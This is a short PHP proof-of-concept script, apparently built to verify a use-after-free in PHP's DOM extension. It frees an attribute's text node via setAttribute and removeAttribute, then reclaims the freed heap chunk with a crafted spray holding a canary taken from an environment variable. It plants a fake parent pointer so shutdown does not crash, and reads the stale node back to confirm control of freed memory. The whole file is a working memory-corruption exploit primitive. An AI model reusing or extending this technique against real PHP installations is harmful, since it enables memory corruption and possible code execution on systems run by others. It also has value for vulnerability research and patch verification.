<?php
register_shutdown_function(function() { exit(0); });

$canary = hex2bin(getenv('RECLAIM_CANARY'));
$clen = strlen($canary);
// Canary at offset 8 (access_offset), fake non-NULL parent at offset 40
// prevents php_libxml_node_free from calling xmlFreeNode during shutdown
$spray = str_repeat("\x00", 8) . $canary . str_repeat("\x00", 24)
       . "\x01\x00\x00\x00\x00\x00\x00\x00" . str_repeat("\x00", 119 - 48);

$sd = new DOMDocument();
$sd->loadXML('<s/>');
$sn = $sd->createTextNode('x');
$sd->documentElement->appendChild($sn);

$doc = new DOMDocument();
$doc->loadXML('<!DOCTYPE root [<!ENTITY e "X">]><root attr="a&e;b"/>');
$child = $doc->documentElement->getAttributeNode('attr')->lastChild;

// FREE: xmlSetProp frees attr children; internal xmlNewText reclaims "b"
$doc->documentElement->setAttribute('attr', '');

// RE-FREE: removeAttribute frees the new text node sitting at "b"'s address
$doc->documentElement->removeAttribute('attr');

// RECLAIM: xmlStrndup(spray, 119) = malloc(120) → reclaims "b" from tcache
$sn->nodeValue = $spray;

// USE: dom_node_node_type_read reads offset 8 from "b" → canary
$child->nodeType;
